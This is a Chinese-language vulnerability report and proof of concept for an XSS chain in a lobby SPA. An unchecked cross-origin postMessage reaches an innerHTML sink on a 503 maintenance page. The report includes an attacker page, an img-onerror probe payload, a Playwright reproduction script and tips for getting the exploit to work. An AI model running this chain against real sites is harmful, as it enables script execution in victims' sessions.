# WG-lobby 系大厅 SPA：跨源 postMessage → 503 维护页 innerHTML → 第一方源内 JS 执行

## 0. 根因与落点

两条链，缺一条都不成立：

1. 全局 message 总线无 origin 校验（见同族条目 `wg-lobby-spa-global-postmessage-bus-noorigin-onbroadcast`）：

```js
// theme-0/chunk-closure-startup.<hash>.js
let e = e => {
  let r = /* JSON.parse(e.data) */;
  if (r.eventType === `onBroadcast`) {
    yS(r.type).emit(r.payload);   // 无 e.origin 校验
    return;
  }
  ...
};
window.addEventListener(`message`, e);
```

2. 事件 SITE_MAINTAIN 的处理器 `b.start` 把验证者数据落进 sessionStorage，并打开同源 503 页：

```js
// /pages/503/index.html
if (info.requestInfo) {
  const xRequestId = info.requestInfo.xRequestId;
  document.querySelector('#accessRestrictedLogInfo').innerHTML = xRequestId;  // ← sink，无转义
}
```

`b.start` 触发链：总线收到 SITE_MAINTAIN → 通过一次性 `siteMaintenanceStatus` 开关 → 用 `res.config.headers['x-request-id']` 组装 requestInfo → `sessionStorage['page-503-payload']` → 打开同源 iframe
`/pages/503/index.html?payloadKey=page-503-payload&title=...&useIframe=true`。
在此之前它会请求 `/pages/503/cocos/maintain-time.json` 拿真实维护状态；只有把大厅页 URL 加上 `mock.useMockMaintainIframe=true` 才会走到 mock 分支，b.start 才会继续往下开 iframe。

响应头无 CSP、503 页无 X-Frame-Options，因此注入的标签会被执行。

## 1. 前置条件

- 受害者只需打开验证者页面（无需登录、无需凭据、无需点击；headless 需 `--disable-popup-blocking`）。
- 受害窗口打开的 URL 必须带 `mock.useMockMaintainIframe=true`，即 `https://<TARGET>/?mock.useMockMaintainIframe=true`。
- 目标页与 503 页都没有 CSP；若有 COOP=same-origin 则 opener 为 null，改用 iframe + `contentWindow.postMessage(...,'*')`（先确认 503 页可被 iframe）。
- 本地起验证页时注意代理绕过：`--proxy-bypass-list=127.0.0.1` 或 Playwright proxy 的 bypass，否则 127.0.0.1 站点也走代理、拿不到 popup 句柄。

## 2. 验证页（任意源，attacker.html）

```html
<!doctype html><meta charset="utf-8"><title>a</title>
<script>
const TARGET = 'https://<TARGET>';
const NONCE  = 'p1n0';
const MSG = {
  eventType: 'onBroadcast',
  type: 'SITE_MAINTAIN',
  payload: {
    ipCheck: false, isSiteFreeze: false, isSiteFreezeAndMaintain: false, check403: false,
    res: {
      config: {
        url: TARGET + '/?artex=' + NONCE,
        headers: {
          'x-request-id':
            '<img src="/__artex_' + NONCE + '_404.png" data-artex="' + NONCE + '" ' +
            'onerror="document.title=\'ARTEX503_' + NONCE + '\';' +
            'window.__artex_hit=(window.__artex_hit||0)+1">'
        }
      },
      data: { code: 999 }
    }
  }
};
window.__w = null; window.__log = [];
window.start = () => {
  window.__w = window.open(TARGET + '/?mock.useMockMaintainIframe=true', 'tgt');
  window.__log.push('open=' + !!window.__w);
  window.__iv = setInterval(() => {
    try { window.__w.postMessage(JSON.stringify(MSG), '*'); window.__log.push('sent'); }
    catch (e) { window.__log.push('err ' + e); }
  }, 600);           // 一次性开关会被消费，必须持续重发
};
</script>
```

要点：
- `data` 对象 / JSON 字符串两种形态都试一次（不同 build 解析路径不同）。
- `res.config.url` 只是标记位，方便在 sessionStorage 里对账；真正被渲染的是 `headers['x-request-id']`。

## 3. Playwright 复现脚本

```python
# chain_503_maintain_innerhtml.py
import json, time, threading, http.server, os
from playwright.sync_api import sync_playwright

TARGET, NONCE, PORT = 'https://<TARGET>', 'p1n0', 18085
BASE = os.path.dirname(os.path.abspath(__file__))

class H(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *a, **k): super().__init__(*a, directory=BASE, **k)
    def log_message(self, *a): pass
srv = http.server.ThreadingHTTPServer(('127.0.0.1', PORT), H)
threading.Thread(target=srv.serve_forever, daemon=True).start()

out = {}
with sync_playwright() as p:
    br = p.chromium.launch(executable_path='/usr/local/bin/chromium', headless=True,
                           chromium_sandbox=False,
                           args=['--no-sandbox', '--disable-popup-blocking',
                                 '--disable-dev-shm-usage', '--disable-features=IsolateOrigins,site-per-process'])
    ctx = br.new_context(viewport={'width': 1280, 'height': 800}, ignore_https_errors=True)
    # 只放行目标站与本地验证页，域外全部 abort（隔离与防误报）
    ctx.route('**/*', lambda r: r.continue_() if ('<TARGET>' in r.request.url or '127.0.0.1' in r.request.url) else r.abort())

    atk = ctx.new_page()
    atk.goto(f'http://127.0.0.1:{PORT}/attacker.html', wait_until='domcontentloaded')
    with ctx.expect_page(timeout=30000) as pi:
        atk.evaluate('()=>window.start()')
    tgt = pi.value
    tgt.add_init_script("""()=>{window.__msgs=[];addEventListener('message',e=>{
        try{window.__msgs.push({origin:e.origin,data:String(e.data).slice(0,200)})}catch(_){}})}""")
    tgt.wait_for_load_state('domcontentloaded', timeout=45000)
    time.sleep(10)                        # 等 SPA 启动包挂上全局监听器

    deadline, hit, ss = time.time() + 70, None, None
    while time.time() < deadline:
        ss = tgt.evaluate("()=>{const v=sessionStorage.getItem('page-503-payload');return v?{len:v.length,has:!!v.includes('"+ NONCE +"')}:null}")
        for f in tgt.frames:
            if '/pages/503/' not in f.url: continue
            try:
                info = f.evaluate("""()=>({url:location.href,title:document.title,
                    hit:window.__artex_hit||0,
                    log_html:(document.querySelector('#accessRestrictedLogInfo')||{}).innerHTML||''})""")
            except Exception:
                continue
            if info.get('hit') or info.get('log_html', '').find('onerror') >= 0:
                hit = info; break
        if hit: break
        time.sleep(1)

    out['ss'] = ss
    out['msgs'] = tgt.evaluate("()=>window.__msgs.slice(0,5)")
    out['hit'] = hit
    print(json.dumps(out, ensure_ascii=False, indent=1))
    br.close()
srv.shutdown()
```

## 4. 判据（必须同时看到）

1. `out.msgs` 出现 `{"origin":"http://127.0.0.1:18085", ...}` —— 跨源消息确实进了总线。
2. `out.ss` 非空，`len ≈ 140000`、`has=true` —— b.start 拿到了我方数据并写入 sessionStorage（一次性开关已赢得）。
3. `out.hit.hit >= 1` 或 `out.hit.title == 'ARTEX503_<nonce>'`，且 `log_html` 原样包含注入串 —— 第一方源内脚本执行。
4. 503 页 console 出现 `init URLSearchParams page-503-payload {...}`，说明它确实读了 payloadKey。
5. **阴性对照**：同流程，`x-request-id` 换成合法 1x1 `data:image/png`（保证 onload、onerror 不可能触发）→ sessionStorage 仍然被写入（与扫描器无关），但 `hit=null`、窗口标题不变。

## 5. 失败时的常见原因

- **URL 少了 `mock.useMockMaintainIframe=true`**：sC 去取 `/pages/503/cocos/maintain-time.json`，后端 404 → b.start 不继续 → 永远没有 503 iframe。这是最常见的一条。
- **发早了**：SPA 启动包没执行完，监听器还没挂。等 10s 以上，或轮询 localStorage/persisted 键出现再发；也可先打一个易观测事件（如 LOGOUT_MULTI_TABS）确认总线活着。
- **只发一次**：siteMaintenanceStatus 是一次性门闩，第一次不满足条件就被消费/忽略；必须 600ms 级持续重发。
- **payload 字段缺项**：`ipCheck / isSiteFreeze / isSiteFreezeAndMaintain / check403` 任一为 true 都会在门前被拦，`res.data.code` 也要凑成 999。
- **popup 被拦 / opener 为 null**：headless 加 `--disable-popup-blocking`；真实浏览器需一次用户交互；COOP=same-origin 时改 iframe + `contentWindow.postMessage`。
- **看到 `origin` 字样就判否**：本项目把 emit 写在 origin 判断之前；且 lobbyPwa 监听器反而有白名单，别混淆两个监听器。
- **注入串没执行**：确认探针标签真的会走到 error 分支（404 路径），`<img src=...>` 指向一个确定 404 的路径；用 data:image/png 做阴性对照能快速排除「被扫描器/观测脚本误判」。
- **代理**：Playwright 走平台代理时必须 bypass 127.0.0.1，否则验证页自身都打不开。
